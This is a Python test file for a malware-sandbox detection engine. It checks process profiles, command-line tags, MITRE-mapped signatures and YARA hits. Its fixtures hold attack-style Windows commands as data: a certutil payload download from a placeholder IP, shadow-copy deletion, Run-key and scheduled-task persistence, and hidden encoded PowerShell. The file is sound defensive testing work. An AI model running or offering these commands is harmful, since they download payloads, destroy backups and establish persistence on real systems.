from __future__ import annotations

from fastapi.testclient import TestClient

from localrun.db import SessionLocal
from localrun.detection import analyze
from localrun.detection.profiles import command_signatures, derive_command_tags, registry_operation
from localrun.main import app

from test_detection import benign_events, create_analysis, event, suspicious_events


def profiles_for(analysis_id: int):
    with SessionLocal() as db:
        return analyze(db, analysis_id).process_profiles


def test_profiles_aggregate_behavior_per_process():
    analysis_id = create_analysis("profile-aggregation-fixture", suspicious_events())
    profiles = {item.pid: item for item in profiles_for(analysis_id)}

    powershell = profiles[200]
    assert powershell.name == "powershell.exe"
    assert powershell.interpreter is True
    assert "Encoded PowerShell" in powershell.tags
    assert powershell.counters["files_created"] == 1
    assert powershell.counters["files_executed"] == 1
    assert powershell.counters["children_spawned"] == 1
    assert 300 in powershell.children
    assert powershell.files[0]["executed"] >= 1

    updater = profiles[300]
    assert updater.state == "terminated" or updater.state == "running"  # no terminate event; stays running
    assert updater.counters["persistence_events"] == 1
    assert updater.counters["dns_queries"] == 1
    assert updater.counters["network_connections"] == 1
    assert updater.counters["services_created"] == 1
    assert updater.counters["scheduled_tasks_created"] == 1
    assert updater.verdict in {"suspicious", "malicious"}
    assert updater.display_class in {"sample", "suspicious"}
    assert any(entry["kind"] == "persistence" for entry in updater.timeline)
    assert any(entry["kind"] == "dns" for entry in updater.timeline)
    assert updater.persistence and updater.persistence[0]["persistence"]

    winword = profiles[100]
    assert winword.parent_name is None  # ppid 50 never observed starting
    assert 200 in winword.children


def test_registry_operations_are_normalized():
    assert registry_operation("create", None) == "CreateKey"
    assert registry_operation("create", "Updater") == "SetValue"
    assert registry_operation("modify", "Updater") == "SetValue"
    assert registry_operation("set", None) == "SetValue"
    assert registry_operation("delete", "Updater") == "DeleteValue"
    assert registry_operation("delete", None) == "DeleteKey"


def test_command_tags_cover_lolbin_and_powershell_semantics():
    tags = derive_command_tags("powershell.exe", "powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -enc SQBFAFgA")
    assert {"Encoded PowerShell", "ExecutionPolicy bypass", "Hidden window", "No PowerShell profile"} <= set(tags)
    assert "Hides file attributes (+h/+s)" in derive_command_tags("attrib.exe", "attrib +s +h C:\\Users\\admin\\AppData\\Roaming\\IntelDriver")
    assert "Creates scheduled task" in derive_command_tags("schtasks.exe", "schtasks /create /tn Updater /tr C:\\evil.exe")
    assert "Deletes volume shadow copies" in derive_command_tags("cmd.exe", 'cmd /c "vssadmin delete shadows /all /quiet"')
    assert "Launches payload from user-writable path" in derive_command_tags("cmd.exe", 'cmd.exe /c "C:\\Users\\admin\\Downloads\\installer.bat"')


def test_vm_sandbox_check_is_tagged_and_signed_with_mitre_technique():
    tags = derive_command_tags("powershell.exe", "powershell.exe -Command \"Get-Process | where {$_.Name -eq 'vmtoolsd'}\"")
    assert "Checks for VM/sandbox artifacts" in tags
    signatures = command_signatures(tags)
    hit = next(item for item in signatures if item["tag"] == "Checks for VM/sandbox artifacts")
    assert hit["mitre"] == "T1497.001"
    assert "sandbox" in hit["description"].lower()


def test_generic_cmdlet_existence_check_is_not_a_vm_check_false_positive():
    # Mirrors a real ANY.RUN sample: checking whether a cmdlet exists is routine
    # PowerShell defensive coding, not virtualization/sandbox evasion.
    tags = derive_command_tags(
        "powershell.exe",
        "\"C:\\WINDOWS\\system32\\WindowsPowerShell\\v1.0\\powershell.exe\" -C \"if (Get-Command Get-CimInstance -ErrorAction SilentlyContinue) { exit 0 } else { exit 1 }\"",
    )
    assert "Checks for VM/sandbox artifacts" not in tags
    assert "Suppresses errors silently" in tags
    signatures = command_signatures(tags)
    hit = next(item for item in signatures if item["tag"] == "Suppresses errors silently")
    assert hit["description"] == "Hides errors and continues executing the command without stopping."


def test_trusted_system_noise_is_classified_but_not_deleted():
    rows = benign_events() + [
        event(0.5, "process", "create", pid=910, ppid=4, name="svchost.exe", path=r"C:\Windows\System32\svchost.exe", target="svchost.exe -k netsvcs", detail='{"signed":true,"signature_valid":"true","publisher":"Microsoft Windows"}'),
        event(1.5, "registry", "modify", pid=910, name="svchost.exe", target=r"HKLM\SYSTEM\CurrentControlSet\Services\Dnscache\Parameters", detail='{"value_name":"CacheLimit"}'),
        event(2.0, "process", "create", pid=920, ppid=4, name="idle-helper.exe", path=r"C:\Windows\System32\idle-helper.exe"),
    ]
    analysis_id = create_analysis("trusted-noise-profile-fixture", rows)
    profiles = {item.pid: item for item in profiles_for(analysis_id)}
    assert profiles[910].display_class == "trusted"
    assert profiles[910].counters["registry_set"] == 1  # telemetry retained, only de-prioritized
    assert profiles[920].display_class in {"trusted", "background"}


def test_new_command_line_rules_fire():
    rows = [
        event(0, "process", "create", pid=950, name="powershell.exe", path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", target="powershell -WindowStyle Hidden -c ping"),
        event(1, "process", "create", pid=951, name="attrib.exe", path=r"C:\Windows\System32\attrib.exe", target="attrib +s +h C:\\Users\\admin\\AppData\\Roaming\\IntelDriver"),
        event(2, "process", "create", pid=952, name="certutil.exe", path=r"C:\Windows\System32\certutil.exe", target="certutil -urlcache -split -f http://192.0.2.7/payload.exe payload.exe"),
        event(3, "process", "create", pid=953, name="cmd.exe", path=r"C:\Windows\System32\cmd.exe", target='cmd /c vssadmin delete shadows /all /quiet'),
        event(4, "process", "create", pid=954, name="reg.exe", path=r"C:\Windows\System32\reg.exe", target=r'reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Updater /d C:\evil.exe'),
    ]
    analysis_id = create_analysis("command-rule-fixture", rows)
    with SessionLocal() as db:
        rules = {item.rule_id for item in analyze(db, analysis_id).findings}
    assert {"POWERSHELL_HIDDEN", "ATTRIB_HIDE", "DOWNLOAD_TOOL_EXEC", "SHADOW_COPY_DELETE", "REG_TOOL_RUNKEY"} <= rules


def test_yara_matches_attach_to_files_and_owning_process(monkeypatch, tmp_path):
    from localrun.detection import engine as engine_module

    dropped = tmp_path / "virus-launcher.exe"
    dropped.write_bytes(b"MZ payload")
    digest = "b" * 64

    def fake_scan(events, sample_pids):
        match = {
            "rule": "LocalRun_Synthetic_Dropper", "namespace": "synthetic", "tags": [],
            "meta": {"description": "synthetic dropper", "severity": "high"},
            "file": str(dropped), "sha256": digest, "severity": "high", "score": 65,
        }
        # attribute to the process that created the file (pid 200 in the fixture)
        return [{**match, "process_pid": 200, "event_id": 1}], {"available": True, "rules_loaded": 1, "compilation_errors": []}

    monkeypatch.setattr(engine_module, "_scan_yara", fake_scan)

    rows = suspicious_events()
    rows[2] = event(2, "file", "create", pid=200, name="powershell.exe", target=str(dropped), sha256=digest)
    analysis_id = create_analysis("yara-profile-fixture", rows)
    profiles = {item.pid: item for item in profiles_for(analysis_id)}

    ps = profiles[200]
    assert ps.counters["yara_hits"] == 1
    assert any(hit["rule"] == "LocalRun_Synthetic_Dropper" for hit in ps.yara)
    assert "YARA match" in ps.relevance_reasons
    matched_file = next(f for f in ps.files if f["path"].lower() == str(dropped).lower())
    assert matched_file["yara"] and matched_file["yara"][0]["rule"] == "LocalRun_Synthetic_Dropper"
    assert any(entry["kind"] == "yara" for entry in ps.timeline)


def test_profile_api_endpoints():
    analysis_id = create_analysis("profile-api-fixture", suspicious_events())
    with TestClient(app) as client:
        triage = client.get(f"/api/analyses/{analysis_id}/triage").json()
        assert triage["process_profiles"]
        summary = next(item for item in triage["process_profiles"] if item["pid"] == 300)
        assert summary["verdict"] in {"suspicious", "malicious"}
        assert "files" not in summary  # summaries stay light

        listing = client.get(f"/api/analyses/{analysis_id}/process-profiles", params={"relevant_only": True}).json()
        assert all(item["relevant"] for item in listing)

        detail = client.get(f"/api/analyses/{analysis_id}/process-profiles/300").json()
        assert detail["files"] is not None
        assert detail["timeline"]
        assert detail["persistence"]
        assert client.get(f"/api/analyses/{analysis_id}/process-profiles/999999").status_code == 404
